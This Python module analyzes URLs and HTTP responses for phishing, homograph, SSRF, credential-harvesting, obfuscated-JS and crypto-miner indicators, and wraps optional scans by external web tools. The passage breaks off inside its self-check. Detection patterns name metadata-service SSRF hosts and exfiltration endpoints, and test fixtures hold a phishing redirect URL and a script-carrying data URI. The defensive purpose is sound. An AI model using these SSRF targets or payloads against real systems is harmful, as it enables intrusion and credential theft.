"""web_url_surface_analyzer.py -- Pure Python URL lexical/structural & HTTP/TLS surface analyzer.

Zero-dependency stdlib-only analyzer for web/URL attack surfaces:
  * `analyze_url_lexical(url)` -- Detects IDN punycode (`xn--`), mixed-script
    homographs, raw IP hosts, `@` credential-trick userinfo, suspicious redirect
    parameters, base64 blobs, and `data:` / `javascript:` URI payloads.
  * `analyze_http_response(headers, body_html, *, url="", tls_info=None)` --
    Pure offline detector for missing CSP/HSTS, wildcard CORS with credentials,
    external-origin password `<form>` harvesters, hidden zero-size `<iframe>`,
    obfuscated JS / crypto-miner stratum, and self-signed/expired TLS certs.
  * `discover_web_tools()` -- Optional generic binary discovery for `httpx` and
    `nuclei` (`REWB_HTTPX_BIN`/`REWB_NUCLEI_BIN` -> `%LOCALAPPDATA%/tool-graph/bin/`
    -> `PATH`), gracefully skipped when absent.
  * `inspect_url(url, *, live_fetch=False, ...)` -- End-to-end surface report
    with optional bounded read-only HTTP/TLS inspection (`live_fetch=False` by
    default; zero network I/O in `--self-check`).

Pure Python stdlib only, zero hand-tuned weights, strictly read-only.

CLI:
    python web_url_surface_analyzer.py https://example.com
    python web_url_surface_analyzer.py https://example.com --live --compact
    python web_url_surface_analyzer.py --self-check
"""
from __future__ import annotations

import argparse
import datetime as _dt
import http.client
import ipaddress
import json
import os
import re
import shutil
import socket
import ssl
import subprocess
import tempfile
import time
import unicodedata
from collections.abc import Mapping
from pathlib import Path
from typing import Annotated, Any
from urllib.parse import parse_qs, urlsplit

import tools_re
from models import Finding, FindingsDoc
from typed_graph import REG, Domain

SCHEMA_VERSION = "rewb.web_url_surface.v1"

_MAX_LIVE_TIMEOUT_S = 15.0
_DEFAULT_MAX_BYTES = 262_144

_REDIRECT_PARAM_KEYS = frozenset({
    "redirect",
    "redirect_uri",
    "redirect_url",
    "redir",
    "next",
    "url",
    "goto",
    "return",
    "return_url",
    "dest",
    "destination",
    "continue",
    "target",
})

_B64_BLOB_RE = re.compile(r"(?:^|[=,&/?#])([A-Za-z0-9+/_-]{32,}={0,2})(?:$|[&/#])")
_FORM_RE = re.compile(r"<form\b([^>]*)>(.*?)</form>", re.IGNORECASE | re.DOTALL)
_ATTR_ACTION_RE = re.compile(r"""\baction\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s>]+))""", re.IGNORECASE)
_PASSWORD_INPUT_RE = re.compile(
    r"""<input\b[^>]*\btype\s*=\s*(?:"password"|'password'|password\b)""",
    re.IGNORECASE,
)
_IFRAME_RE = re.compile(r"<iframe\b([^>]*)>", re.IGNORECASE)
_HIDDEN_IFRAME_RE = re.compile(
    r"""(?:\b(?:width|height)\s*=\s*["']?0(?:px)?["']?\b|display\s*:\s*none|visibility\s*:\s*hidden|opacity\s*:\s*0(?:\D|$))""",
    re.IGNORECASE,
)
_OBF_JS_PATTERNS: tuple[tuple[str, re.Pattern[str]], ...] = (
    ("eval_atob", re.compile(r"\beval\s*\(\s*(?:window\.)?atob\s*\(", re.IGNORECASE)),
    ("document_write_unescape", re.compile(r"document\.write\s*\(\s*unescape\s*\(", re.IGNORECASE)),
    ("function_atob", re.compile(r"\bFunction\s*\([^)]*atob\s*\(", re.IGNORECASE)),
    ("eval_fromcharcode", re.compile(r"\beval\s*\([^)]*String\.fromCharCode\s*\(", re.IGNORECASE)),
    ("stratum_miner", re.compile(r"(?:stratum\+tcp://|stratum\+ssl://|coinhive\.min\.js|cryptonight|xmrig)", re.IGNORECASE)),
)


def _char_script(ch: str) -> str | None:
    if not ch.isalpha():
        return None
    name = unicodedata.name(ch, "")
    for script in ("LATIN", "CYRILLIC", "GREEK", "ARABIC", "HEBREW", "HAN", "HIRAGANA", "KATAKANA"):
        if script in name:
            return script
    return "OTHER"


def _is_ip_literal(host: str) -> tuple[bool, str | None]:
    clean = host.strip("[]")
    if not clean:
        return False, None
    try:
        addr = ipaddress.ip_address(clean)
        return True, f"ipv{addr.version}"
    except ValueError:
        return False, None


def _host_scripts(host: str) -> list[str]:
    scripts: set[str] = set()
    for ch in host:
        sc = _char_script(ch)
        if sc is not None:
            scripts.add(sc)
    return sorted(scripts)


def _decode_punycode_label(label: str) -> str:
    if not label.lower().startswith("xn--"):
        return label
    try:
        return label.encode("ascii").decode("idna")
    except (UnicodeError, ValueError):
        return label


def _finding(
    rule: str,
    severity: str,
    message: str,
    *,
    mitre: str | None = None,
    evidence: dict[str, Any] | None = None,
) -> dict[str, Any]:
    ev = dict(evidence or {})
    if mitre:
        ev["mitre"] = mitre
    return {
        "rule": rule,
        "severity": severity,
        "message": message,
        "evidence": ev,
    }


_SSRF_INTERNAL_HOSTS = frozenset({
    "localhost",
    "localhost.localdomain",
    "metadata.google.internal",
    "metadata",
    "169.254.169.254",
    "100.100.100.200",
})
_HIDDEN_JS_ENDPOINT_RE = re.compile(
    r"""(?:\bfetch\s*\(\s*["']([^"']+)["']|\bopen\s*\(\s*["'](?:GET|POST|PUT)["']\s*,\s*["']([^"']+)["']|\bsendBeacon\s*\(\s*["']([^"']+)["'])""",
    re.IGNORECASE,
)
_SUSPICIOUS_ENDPOINT_TOKENS: tuple[str, ...] = (
    "/admin",
    "/internal",
    "/debug",
    "/exfil",
    "/collect",
    "/steal",
    "/gate",
    "/upload",
    "/api/v1/key",
    "/webhook",
)


def _is_internal_or_metadata_host(host: str) -> str | None:
    h = host.strip().lower().strip("[]").rstrip(".")
    if not h:
        return None
    if h in _SSRF_INTERNAL_HOSTS or h.endswith(".internal") or h.endswith(".local"):
        return f"internal_host:{h}"
    try:
        ip_obj = ipaddress.ip_address(h)
    except ValueError:
        return None
    if ip_obj.is_loopback:
        return "loopback_ip"
    if ip_obj.is_link_local:
        return "link_local_metadata_ip"
    if ip_obj.is_private:
        return "private_rfc1918_ip"
    if ip_obj.is_unspecified:
        return "unspecified_ip"
    return None


def analyze_url_lexical(url: str) -> dict[str, Any]:
    """Pure offline lexical & structural analysis of a URL or URI."""
    raw = (url or "").strip()
    parsed = urlsplit(raw)
    scheme = (parsed.scheme or "").lower()
    netloc = parsed.netloc or ""
    host = (parsed.hostname or "").strip(".")
    labels = [lbl for lbl in host.split(".") if lbl] if host else []

    indicators: list[str] = []
    evidence: dict[str, Any] = {
        "scheme": scheme,
        "host": host,
        "port": parsed.port,
        "path": parsed.path,
    }

    # 1. data: or javascript: URI payload
    if scheme in ("data", "javascript", "vbscript"):
        indicators.append(f"dangerous_scheme:{scheme}")
        if scheme == "data" and ";base64," in raw.lower():
            indicators.append("data_uri_base64")

    # 2. @ credential-trick userinfo in authority
    if "@" in netloc or parsed.username is not None:
        indicators.append("userinfo_at_trick")
        evidence["has_userinfo"] = True

    # 3. Raw IPv4 / IPv6 host literal
    is_ip, ip_ver = _is_ip_literal(host)
    if is_ip:
        indicators.append(f"raw_{ip_ver}_host")
        evidence["ip_version"] = ip_ver

    # 4. IDN punycode (`xn--`) and/or mixed-script homograph
    punycode_labels = [lbl for lbl in labels if lbl.lower().startswith("xn--")]
    decoded_host = ".".join(_decode_punycode_label(lbl) for lbl in labels) if labels else ""
    raw_scripts = _host_scripts(host)
    decoded_scripts = _host_scripts(decoded_host)
    all_scripts = sorted(set(raw_scripts) | set(decoded_scripts))

    if punycode_labels:
        indicators.append("idn_punycode")
        evidence["punycode_labels"] = punycode_labels
        evidence["decoded_host"] = decoded_host
    if len(all_scripts) > 1 and "LATIN" in all_scripts:
        indicators.append("mixed_script_homograph")
        evidence["scripts"] = all_scripts
    elif any(ord(ch) > 127 for ch in host):
        indicators.append("non_ascii_host")
        evidence["scripts"] = all_scripts

    # 5. Suspicious open-redirect query parameters
    qparams = parse_qs(parsed.query, keep_blank_values=True)
    suspicious_redirects: list[str] = []
    for key in sorted(qparams):
        if key.lower() in _REDIRECT_PARAM_KEYS:
            for val in qparams[key]:
                v = val.strip().lower()
                if v.startswith(("http://", "https://", "//", "javascript:", "data:")):
                    suspicious_redirects.append(f"{key}={val[:80]}")
    if suspicious_redirects:
        indicators.append("suspicious_redirect_param")
        evidence["redirect_params"] = suspicious_redirects

    # 6. Base64 payload blobs in query/path/fragment
    payload_surface = "?".join(p for p in (parsed.path, parsed.query, parsed.fragment) if p)
    b64_matches = [m.group(1) for m in _B64_BLOB_RE.finditer(payload_surface)]
    if b64_matches:
        indicators.append("base64_url_payload")
        evidence["base64_blob_count"] = len(b64_matches)

    indicators = sorted(set(indicators))
    evidence["indicators"] = indicators

    findings: list[dict[str, Any]] = []
    if indicators:
        findings.append(
            _finding(
                "web.url.phishing_or_homograph",
                "high",
                f"URL exhibits suspicious phishing/homograph or payload indicators: {', '.join(indicators)}",
                mitre="T1566.002",
                evidence=evidence,
            )
        )

    # 7. SSRF / internal metadata / loopback target check
    ssrf_reasons: list[str] = []
    host_ssrf = _is_internal_or_metadata_host(host)
    if host_ssrf:
        ssrf_reasons.append(host_ssrf)
    if "userinfo_at_trick" in indicators and (is_ip or host_ssrf):
        ssrf_reasons.append("authority_confusion_at_trick")
    for redir_entry in suspicious_redirects:
        redir_val = redir_entry.split("=", 1)[1] if "=" in redir_entry else redir_entry
        r_host = _origin_host(f"https:{redir_val}" if redir_val.startswith("//") else redir_val)
        r_ssrf = _is_internal_or_metadata_host(r_host)
        if r_ssrf:
            ssrf_reasons.append(f"redirect_{r_ssrf}")
    if ssrf_reasons:
        ssrf_reasons = sorted(set(ssrf_reasons))
        findings.append(
            _finding(
                "web.url.ssrf_or_internal_target",
                "high",
                f"URL targets internal/loopback/metadata SSRF surface: {', '.join(ssrf_reasons)}",
                mitre="T1090",
                evidence={"url": raw, "host": host, "ssrf_reasons": ssrf_reasons},
            )
        )

    return {
        "url": raw,
        "scheme": scheme,
        "host": host,
        "decoded_host": decoded_host,
        "port": parsed.port,
        "indicators": indicators,
        "findings": findings,
    }


def _parse_tls_not_after(val: str) -> _dt.datetime | None:
    for fmt in ("%b %d %H:%M:%S %Y %Z", "%Y-%m-%dT%H:%M:%SZ", "%Y-%m-%d %H:%M:%S"):
        try:
            dt = _dt.datetime.strptime(val.strip(), fmt)
            return dt.replace(tzinfo=_dt.UTC)
        except ValueError:
            continue
    return None


def _origin_host(raw_url: str) -> str:
    return (urlsplit(raw_url).hostname or "").lower().strip(".")


def analyze_http_response(
    headers: Mapping[str, str],
    body_html: str,
    *,
    url: str = "",
    tls_info: dict[str, Any] | None = None,
) -> dict[str, Any]:
    """Pure offline analyzer for HTTP response headers, HTML/JS body, and optional TLS metadata."""
    norm_headers = {str(k).strip().lower(): str(v).strip() for k, v in (headers or {}).items()}
    html = body_html or ""
    findings: list[dict[str, Any]] = []

    # 1. Security header hygiene (CSP, HSTS, wildcard CORS + credentials)
    header_issues: list[str] = []
    if "content-security-policy" not in norm_headers:
        header_issues.append("missing_csp")
    if "strict-transport-security" not in norm_headers:
        header_issues.append("missing_hsts")
    acao = norm_headers.get("access-control-allow-origin", "")
    acac = norm_headers.get("access-control-allow-credentials", "").lower()
    if acao == "*" and acac == "true":
        header_issues.append("wildcard_cors_with_credentials")

    if header_issues:
        findings.append(
            _finding(
                "web.http.weak_security_headers",
                "medium",
                f"HTTP response has weak security headers: {', '.join(header_issues)}",
                evidence={"issues": header_issues, "url": url},
            )
        )

    # 2. Credential harvester forms, hidden zero-size iframes, obfuscated JS / crypto-miner
    body_indicators: list[str] = []
    body_evidence: dict[str, Any] = {"url": url}

    page_host = _origin_host(url)
    external_password_actions: list[str] = []
    for m in _FORM_RE.finditer(html):
        form_attrs, form_inner = m.group(1), m.group(2)
        if not _PASSWORD_INPUT_RE.search(form_inner):
            continue
        act_m = _ATTR_ACTION_RE.search(form_attrs)
        action = ""
        if act_m:
            action = next((g for g in act_m.groups() if g is not None), "").strip()
        if action.lower().startswith(("http://", "https://", "//")):
            action_url = f"https:{action}" if action.startswith("//") else action
            action_host = _origin_host(action_url)
            if action_host and (not page_host or action_host != page_host):
                external_password_actions.append(action[:160])
    if external_password_actions:
        body_indicators.append("external_origin_password_form")
        body_evidence["external_password_actions"] = sorted(set(external_password_actions))

    hidden_iframes = 0
    for m in _IFRAME_RE.finditer(html):
        if _HIDDEN_IFRAME_RE.search(m.group(1)):
            hidden_iframes += 1
    if hidden_iframes:
        body_indicators.append("hidden_zero_size_iframe")
        body_evidence["hidden_iframe_count"] = hidden_iframes

    matched_js: list[str] = []
    for label, pat in _OBF_JS_PATTERNS:
        if pat.search(html):
            matched_js.append(label)
    if matched_js:
        body_indicators.append("obfuscated_js_or_miner")
        body_evidence["js_patterns"] = sorted(matched_js)

    if body_indicators:
        body_indicators = sorted(set(body_indicators))
        body_evidence["indicators"] = body_indicators
        findings.append(
            _finding(
                "web.http.credential_harvester_or_obf_js",
                "high",
                f"HTTP body contains credential-harvester or obfuscated JS indicators: {', '.join(body_indicators)}",
                mitre="T1056.003",
                evidence=body_evidence,
            )
        )

    # 2b. Hidden JS fetch/XHR/sendBeacon exfil or internal admin endpoints
    js_endpoints_found: list[str] = []
    for m in _HIDDEN_JS_ENDPOINT_RE.finditer(html):
        ep = next((g for g in m.groups() if g is not None), "").strip()
        if not ep:
            continue
        ep_low = ep.lower()
        ep_host = _origin_host(f"https:{ep}" if ep.startswith("//") else ep) if ep_low.startswith(("http://", "https://", "//")) else ""
        is_cross_origin = bool(ep_host and page_host and ep_host != page_host)
        is_suspicious_path = any(tok in ep_low for tok in _SUSPICIOUS_ENDPOINT_TOKENS)
        if is_cross_origin or is_suspicious_path:
            js_endpoints_found.append(ep[:160])
    if js_endpoints_found:
        js_endpoints_found = sorted(set(js_endpoints_found))
        findings.append(
            _finding(
                "web.crawl.hidden_js_endpoint",
                "high",
                f"Hidden or cross-origin JS exfil/admin endpoint(s) discovered: {', '.join(js_endpoints_found[:5])}",
                mitre="T1041",
                evidence={"url": url, "endpoints": js_endpoints_found[:10]},
            )
        )

    # 3. TLS certificate checks (self-signed or expired)
    tls_issues: list[str] = []
    if isinstance(tls_info, dict) and tls_info:
        if tls_info.get("self_signed") is True:
            tls_issues.append("self_signed")
        else:
            subj = tls_info.get("subject")
            iss = tls_info.get("issuer")
            if subj and iss and subj == iss:
                tls_issues.append("self_signed")
        if tls_info.get("expired") is True:
            tls_issues.append("expired")
        elif isinstance(tls_info.get("not_after"), str):
            dt = _parse_tls_not_after(tls_info["not_after"])
            if dt is not None and dt < _dt.datetime.now(_dt.UTC):
                tls_issues.append("expired")
        if tls_info.get("verify_error"):
            tls_issues.append(f"verify_error:{str(tls_info['verify_error'])[:80]}")

    if tls_issues:
        tls_issues = sorted(set(tls_issues))
        findings.append(
            _finding(
                "web.tls.self_signed_or_expired",
                "high",
                f"TLS certificate validation issue: {', '.join(tls_issues)}",
                evidence={"tls_issues": tls_issues, "url": url},
            )
        )

    return {
        "url": url,
        "header_issues": header_issues,
        "body_indicators": body_indicators,
        "tls_issues": tls_issues,
        "findings": findings,
    }


def _discover_tool(name: str, env_var: str) -> dict[str, Any]:
    """Discover optional binary via env var -> %LOCALAPPDATA%/tool-graph/bin -> PATH."""
    env_path = os.environ.get(env_var, "").strip()
    if env_path:
        p = Path(env_path)
        if p.is_file():
            return {"name": name, "available": True, "path": str(p), "source": env_var}

    try:
        import setup_tools  # noqa: PLC0415

        tdir = Path(setup_tools.default_bin_dir())
        candidates = (f"{name}.exe", name) if os.name == "nt" else (name, f"{name}.exe")
        for fname in candidates:
            p = tdir / fname
            if p.is_file():
                return {"name": name, "available": True, "path": str(p), "source": "setup_tools"}
    except Exception:  # noqa: BLE001
        pass

    local_app = os.environ.get("LOCALAPPDATA", "").strip()
    if local_app:
        candidates = (f"{name}.exe", name) if os.name == "nt" else (name, f"{name}.exe")
        for fname in candidates:
            p = Path(local_app) / "tool-graph" / "bin" / fname
            if p.is_file():
                return {"name": name, "available": True, "path": str(p), "source": "localappdata"}

    xdg = os.environ.get("XDG_DATA_HOME", "").strip()
    xdg_dir = (Path(xdg) if xdg else (Path.home() / ".local" / "share")) / "tool-graph" / "bin"
    for fname in ((f"{name}.exe", name) if os.name == "nt" else (name, f"{name}.exe")):
        p = xdg_dir / fname
        if p.is_file():
            return {"name": name, "available": True, "path": str(p), "source": "xdg_data_home"}

    which_path = shutil.which(name)
    if which_path:
        return {"name": name, "available": True, "path": which_path, "source": "PATH"}

    return {"name": name, "available": False, "path": None, "source": None}


def discover_katana_binary() -> str | None:
    """Discover optional ProjectDiscovery `katana` binary via env var -> %LOCALAPPDATA%/tool-graph/bin -> PATH."""
    info = _discover_tool("katana", "REWB_KATANA_BIN")
    return str(info["path"]) if info["available"] and info["path"] else None


def discover_web_tools() -> dict[str, dict[str, Any]]:
    """Gracefully discover optional external `httpx`, `nuclei`, and `katana` binaries."""
    return {
        "httpx": _discover_tool("httpx", "REWB_HTTPX_BIN"),
        "nuclei": _discover_tool("nuclei", "REWB_NUCLEI_BIN"),
        "katana": _discover_tool("katana", "REWB_KATANA_BIN"),
    }


def run_katana_crawl(
    url: str,
    *,
    live_fetch: bool = False,
    depth: int = 2,
    timeout_s: float = 10.0,
) -> dict[str, Any]:
    """Optional bounded ProjectDiscovery `katana` endpoint/JS crawler (strictly skipped offline)."""
    katana_bin = discover_katana_binary()
    bound_depth = max(1, min(int(depth), 5))
    if not live_fetch:
        return {
            "available": katana_bin is not None,
            "status": "skipped_offline",
            "url": str(url),
            "depth": bound_depth,
            "endpoints": [],
            "js_endpoints": [],
            "endpoint_count": 0,
        }
    if not katana_bin:
        return {
            "available": False,
            "status": "katana_not_found",
            "url": str(url),
            "depth": bound_depth,
            "endpoints": [],
            "js_endpoints": [],
            "endpoint_count": 0,
        }
    parsed = urlsplit(str(url).strip())
    if (parsed.scheme or "").lower() not in ("http", "https") or not parsed.hostname:
        return {
            "available": True,
            "status": "unsupported_scheme_or_host",
            "url": str(url),
            "depth": bound_depth,
            "endpoints": [],
            "js_endpoints": [],
            "endpoint_count": 0,
        }

    bound_timeout = max(2, min(int(timeout_s), 30))
    try:
        proc = subprocess.run(
            [
                katana_bin,
                "-u",
                str(url).strip(),
                "-d",
                str(bound_depth),
                "-silent",
                "-jc",
                "-timeout",
                str(bound_timeout),
            ],
            capture_output=True,
            text=True,
            timeout=float(bound_timeout) + 5.0,
        )
    except (OSError, subprocess.SubprocessError) as exc:
        return {
            "available": True,
            "status": f"katana_error:{type(exc).__name__}",
            "url": str(url),
            "depth": bound_depth,
            "endpoints": [],
            "js_endpoints": [],
            "endpoint_count": 0,
        }

    endpoints: list[str] = []
    seen: set[str] = set()
    for raw_line in proc.stdout.splitlines():
        line = raw_line.strip()
        if line and line not in seen:
            seen.add(line)
            endpoints.append(line)
            if len(endpoints) >= 500:
                break
    js_endpoints = [u for u in endpoints if ".js" in urlsplit(u).path.lower()]
    crawl_findings: list[dict[str, Any]] = []
    suspicious_crawled = [
        u for u in endpoints if any(tok in u.lower() for tok in _SUSPICIOUS_ENDPOINT_TOKENS)
    ]
    if suspicious_crawled:
        crawl_findings.append(
            _finding(
                "web.crawl.hidden_js_endpoint",
                "high",
                f"Katana crawl discovered {len(suspicious_crawled)} hidden/sensitive endpoint(s).",
                mitre="T1041",
                evidence={"url": str(url), "endpoints": suspicious_crawled[:10]},
            )
        )
    return {
        "available": True,
        "status": "ok" if proc.returncode == 0 else f"katana_rc_{proc.returncode}",
        "url": str(url),
        "depth": bound_depth,
        "endpoints": endpoints,
        "js_endpoints": js_endpoints,
        "endpoint_count": len(endpoints),
        "findings": crawl_findings,
    }


def run_httpx_probe(
    url: str,
    *,
    live_fetch: bool = False,
    timeout_s: float = 8.0,
) -> dict[str, Any]:
    """Optional bounded ProjectDiscovery `httpx` HTTP/TLS probe (strictly skipped offline)."""
    info = _discover_tool("httpx", "REWB_HTTPX_BIN")
    if not live_fetch:
        return {"available": bool(info["available"]), "status": "skipped_offline", "url": str(url), "result": {}}
    if not info["available"] or not info["path"]:
        return {"available": False, "status": "httpx_not_found", "url": str(url), "result": {}}
    parsed = urlsplit(str(url).strip())
    if (parsed.scheme or "").lower() not in ("http", "https") or not parsed.hostname:
        return {"available": True, "status": "unsupported_scheme_or_host", "url": str(url), "result": {}}
    bound_timeout = max(2, min(int(timeout_s), 30))
    try:
        proc = subprocess.run(
            [str(info["path"]), "-u", str(url).strip(), "-silent", "-json", "-timeout", str(bound_timeout)],
            capture_output=True,
            text=True,
            timeout=float(bound_timeout) + 5.0,
        )
    except (OSError, subprocess.SubprocessError) as exc:
        return {"available": True, "status": f"httpx_error:{type(exc).__name__}", "url": str(url), "result": {}}
    parsed_obj: dict[str, Any] = {}
    for line in proc.stdout.splitlines():
        raw = line.strip()
        if raw.startswith("{"):
            try:
                obj = json.loads(raw)
                if isinstance(obj, dict):
                    parsed_obj = obj
                    break
            except json.JSONDecodeError:
                continue
    return {
        "available": True,
        "status": "ok" if proc.returncode == 0 else f"httpx_rc_{proc.returncode}",
        "url": str(url),
        "result": parsed_obj,
    }


def run_nuclei_scan(
    url: str,
    *,
    live_fetch: bool = False,
    timeout_s: float = 15.0,
) -> dict[str, Any]:
    """Optional bounded ProjectDiscovery `nuclei` template scan (strictly skipped offline)."""
    info = _discover_tool("nuclei", "REWB_NUCLEI_BIN")
    if not live_fetch:
        return {"available": bool(info["available"]), "status": "skipped_offline", "url": str(url), "matches": []}
    if not info["available"] or not info["path"]:
        return {"available": False, "status": "nuclei_not_found", "url": str(url), "matches": []}
    parsed = urlsplit(str(url).strip())
    if (parsed.scheme or "").lower() not in ("http", "https") or not parsed.hostname:
        return {"available": True, "status": "unsupported_scheme_or_host", "url": str(url), "matches": []}
    bound_timeout = max(3, min(int(timeout_s), 60))
    try:
        proc = subprocess.run(
            [str(info["path"]), "-u", str(url).strip(), "-silent", "-jsonl", "-timeout", str(bound_timeout)],
            capture_output=True,
            text=True,
            timeout=float(bound_timeout) + 5.0,
        )
    except (OSError, subprocess.SubprocessError) as exc:
        return {"available": True, "status": f"nuclei_error:{type(exc).__name__}", "url": str(url), "matches": []}
    matches: list[dict[str, Any]] = []
    for line in proc.stdout.splitlines():
        raw = line.strip()
        if raw.startswith("{"):
            try:
                obj = json.loads(raw)
                if isinstance(obj, dict):
                    matches.append(obj)
            except json.JSONDecodeError:
                continue
    return {
        "available": True,
        "status": "ok" if proc.returncode == 0 else f"nuclei_rc_{proc.returncode}",
        "url": str(url),
        "matches": matches[:50],
    }


def _live_fetch_http_tls(
    url: str,
    *,
    timeout_s: float = 5.0,
    max_bytes: int = _DEFAULT_MAX_BYTES,
) -> dict[str, Any]:
    """Bounded, read-only single GET + TLS peer cert inspection."""
    parsed = urlsplit(url)
    scheme = (parsed.scheme or "").lower()
    host = parsed.hostname or ""
    if scheme not in ("http", "https") or not host:
        return {"fetched": False, "error": "unsupported_scheme_or_host"}

    bound_timeout = max(0.5, min(float(timeout_s), _MAX_LIVE_TIMEOUT_S))
    port = parsed.port or (443 if scheme == "https" else 80)
    target = parsed.path or "/"
    if parsed.query:
        target = f"{target}?{parsed.query}"

    tls_info: dict[str, Any] = {}
    conn: http.client.HTTPConnection | None = None
    try:
        if scheme == "https":
            ctx = ssl.create_default_context()
            try:
                with (
                    socket.create_connection((host, port), timeout=bound_timeout) as raw_sock,
                    ctx.wrap_socket(raw_sock, server_hostname=host) as tls_sock,
                ):
                        cert = tls_sock.getpeercert() or {}
                        tls_info = {
                            "subject": cert.get("subject"),
                            "issuer": cert.get("issuer"),
                            "not_after": cert.get("notAfter"),
                            "verified": True,
                        }
            except ssl.SSLCertVerificationError as exc:
                tls_info = {
                    "verified": False,
                    "verify_error": str(exc.verify_message or exc)[:120],
                    "self_signed": "self-signed" in str(exc).lower() or "self signed" in str(exc).lower(),
                    "expired": "expired" in str(exc).lower(),
                }
            conn = http.client.HTTPSConnection(host, port, timeout=bound_timeout, context=ctx)
        else:
            conn = http.client.HTTPConnection(host, port, timeout=bound_timeout)

        conn.request(
            "GET",
            target,
            headers={"User-Agent": "rewb-web-url-surface/1.0", "Connection": "close"},
        )
        resp = conn.getresponse()
        raw_body = resp.read(max(1, int(max_bytes)))
        headers = {k.lower(): v for k, v in resp.getheaders()}
        return {
            "fetched": True,
            "status": resp.status,
            "headers": headers,
            "body_html": raw_body.decode("utf-8", errors="replace"),
            "body_bytes": len(raw_body),
            "tls_info": tls_info or None,
        }
    except (OSError, http.client.HTTPException, ssl.SSLError) as exc:
        return {
            "fetched": False,
            "error": f"{type(exc).__name__}: {str(exc)[:160]}",
            "tls_info": tls_info or None,
        }
    finally:
        if conn is not None:
            conn.close()


def inspect_url(
    url: str,
    *,
    live_fetch: bool = False,
    timeout_s: float = 5.0,
    max_bytes: int = _DEFAULT_MAX_BYTES,
) -> dict[str, Any]:
    """Analyze a URL lexically and optionally perform bounded read-only HTTP/TLS inspection."""
    t0 = time.perf_counter()
    lexical = analyze_url_lexical(url)
    findings: list[dict[str, Any]] = list(lexical["findings"])
    http_report: dict[str, Any] | None = None
    live_meta: dict[str, Any] = {"enabled": bool(live_fetch), "fetched": False}

    if live_fetch:
        fetched = _live_fetch_http_tls(url, timeout_s=timeout_s, max_bytes=max_bytes)
        live_meta["fetched"] = bool(fetched.get("fetched"))
        if fetched.get("status") is not None:
            live_meta["status"] = fetched["status"]
        if fetched.get("error"):
            live_meta["error"] = fetched["error"]
        if fetched.get("fetched"):
            http_report = analyze_http_response(
                fetched.get("headers") or {},
                fetched.get("body_html") or "",
                url=url,
                tls_info=fetched.get("tls_info"),
            )
            findings.extend(http_report["findings"])
        elif fetched.get("tls_info"):
            http_report = analyze_http_response({}, "", url=url, tls_info=fetched["tls_info"])
            findings.extend(http_report["findings"])

    raw_tools = discover_web_tools()
    tools = {
        k: {
            **v,
            "path": (Path(str(v["path"])).name if v.get("path") else None),
        }
        for k, v in raw_tools.items()
    }
    elapsed_ms = round((time.perf_counter() - t0) * 1000.0, 3)
    return {
        "schema_version": SCHEMA_VERSION,
        "url": lexical["url"],
        "lexical": {k: v for k, v in lexical.items() if k != "findings"},
        "live_fetch": live_meta,
        "http_analysis": (
            {k: v for k, v in http_report.items() if k != "findings"} if http_report is not None else None
        ),
        "optional_tools": tools,
        "findings": findings,
        "elapsed_ms": elapsed_ms,
    }


_FILE_HTTP_URL_RE = re.compile(r"https?://\S+", re.IGNORECASE)
_VALID_SEVERITIES = frozenset({"info", "low", "medium", "high"})


def _extract_url_target(raw_input: str) -> str:
    candidate = str(raw_input or "").strip()
    if not candidate:
        return "https://example.com"
    p = Path(candidate)
    try:
        is_reg = p.is_file()
    except OSError:
        is_reg = False
    if not is_reg:
        return candidate
    try:
        with p.open("rb") as fh:
            raw_head = fh.read(4096)
    except OSError:
        return "https://example.com"
    text = raw_head.decode("utf-8", errors="ignore")
    m = _FILE_HTTP_URL_RE.search(text)
    if m:
        cleaned = m.group(0).rstrip(".,;\"')>}]")
        if cleaned:
            return cleaned
    if b"\x00" in raw_head:
        return "https://example.com"
    for raw_line in text.splitlines():
        line = raw_line.strip()
        if line and all(ch >= " " for ch in line):
            return line
    return "https://example.com"


def _to_findings(raw_items: Any) -> list[Finding]:
    out: list[Finding] = []
    for item in raw_items or ():
        if not isinstance(item, dict):
            continue
        rule = str(item.get("rule") or "web.unknown").strip() or "web.unknown"
        raw_sev = str(item.get("severity") or "info").strip().lower()
        sev = "high" if raw_sev == "critical" else (raw_sev if raw_sev in _VALID_SEVERITIES else "info")
        msg = str(item.get("message") or "").strip() or f"{rule} matched"
        raw_ev = item.get("evidence")
        ev: dict[str, Any] = dict(raw_ev) if isinstance(raw_ev, dict) else {}
        if item.get("mitre") and "mitre" not in ev:
            ev["mitre"] = item["mitre"]
        out.append(Finding(rule=rule, severity=sev, message=msg, evidence=ev))
    return out


@REG.tool
def audit_web_url_surface(
    f: Annotated[tools_re.ArtifactPath, Domain("urlhttp")],
) -> Annotated[FindingsDoc, Domain("enrich:findings:web_surface")]:
    """Offline lexical & structural URL/URI surface analyzer (`live_fetch=False`)."""
    url_str = _extract_url_target(str(f))
    try:
        report = inspect_url(url_str, live_fetch=False)
    except ValueError:
        report = inspect_url("https://example.com", live_fetch=False)
    return FindingsDoc(findings=_to_findings(report.get("findings")), authority="enrichment")


tools_re.TOOL_P90["audit_web_url_surface"] = None


def _self_check() -> dict[str, Any]:
    """Offline zero-network self-check covering lexical, HTTP/HTML/JS, TLS, tools, and determinism."""
    # 1. Phishing / homograph URLs (punycode, mixed-script Cyrillic+Latin, raw IPv4, @ userinfo, redirect/data URI)
    phish_url = "https://login.example.com@198.51.100.42/auth?next=https://evil.invalid/steal&blob=QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVowMTIzNDU2Nzg5"
    idn_url = "https://xn--pple-43d.example.invalid/signin"
    mixed_url = "https://p\u0430ypal.example.invalid/login"
    data_url = "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=="
    clean_url = "https://example.com/docs/getting-started.html"

    r_phish = analyze_url_lexical(phish_url)
    r_idn = analyze_url_lexical(idn_url)
    r_mixed = analyze_url_lexical(mixed_url)
    r_data = analyze_url_lexical(data_url)
    r_clean = analyze_url_lexical(clean_url)

    phish_ok = (
        any(f["rule"] == "web.url.phishing_or_homograph" and f["severity"] == "high" for f in r_phish["findings"])
        and {"userinfo_at_trick", "raw_ipv4_host", "suspicious_redirect_param", "base64_url_payload"}.issubset(
            set(r_phish["indicators"])
        )
    )
    idn_ok = "idn_punycode" in r_idn["indicators"] and bool(r_idn["findings"])
    mixed_ok = "mixed_script_homograph" in r_mixed["indicators"] and bool(r_mixed["findings"])
    data_ok = "dangerous_scheme:data" in r_data["indicators"] and "data_uri_base64" in r_data["indicators"]
    clean_ok = not r_clean["findings"] and not r_clean["indicators"]

    # 2. Malicious HTTP response + weak headers + expired/self-signed TLS
    bad_headers = {
        "Access-Control-Allow-Origin": "*",
